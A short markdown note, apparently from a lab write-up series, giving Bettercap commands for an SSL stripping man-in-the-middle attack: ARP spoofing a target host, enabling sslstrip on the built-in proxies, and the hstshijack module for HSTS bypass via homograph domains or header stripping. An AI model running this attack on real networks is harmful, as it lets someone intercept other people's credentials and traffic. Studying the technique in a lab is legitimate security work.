# SSL Stripping — Bettercap `sslstrip` and `hstshijack` Modules

Modern, actively maintained alternative to classic sslstrip.

```
set arp.spoof.targets 192.168.1.10
arp.spoof on
set net.sniff.local true
net.sniff on
set http.proxy.sslstrip true
http.proxy on
set https.proxy.sslstrip true
https.proxy on
```

## Breakdown

| Command | Meaning |
|---|---|
| `set http.proxy.sslstrip true` / `set https.proxy.sslstrip true` | Enables the stripping behavior on Bettercap's built-in HTTP/HTTPS proxies: rewrites outgoing `https://` links to `http://` and intercepts redirects, as described in `01-mechanism.md`. |
| `http.proxy on` / `https.proxy on` | Starts the transparent proxies that actually perform the interception (these replace the manual iptables + sslstrip combination — Bettercap handles the redirection internally). |
| `set net.sniff.local true` | Ensures locally-sourced/destined traffic is sniffed too, relevant in some lab networking setups. |

## HSTS-protected domains

For HSTS-protected domains specifically, Bettercap's dedicated module:

```
hstshijack on
```

This applies additional tricks (e.g. serving visually-similar homograph domains, or stripping the HSTS header itself from responses before HSTS is cached by the browser) — read the module's own help inside Bettercap (`help hstshijack`) since behavior has changed across versions, and document the specific version used when writing this up.
